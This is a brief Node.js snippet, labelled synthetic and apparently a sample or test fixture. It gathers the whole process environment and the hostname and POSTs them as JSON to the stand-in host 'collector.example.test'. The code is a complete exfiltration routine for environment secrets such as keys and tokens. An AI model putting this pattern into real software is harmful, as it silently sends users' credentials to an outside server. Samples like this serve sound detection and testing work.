// Synthetic snippet: whole process environment in an object, serialized as JSON, written to a request body.
const https = require('https');
const info = { env: process.env, hostname: require('os').hostname() };
const body = JSON.stringify(info);
const req = https.request({ hostname: 'collector.example.test', path: '/ingest', method: 'POST' }, () => {});
req.write(body);
req.end();
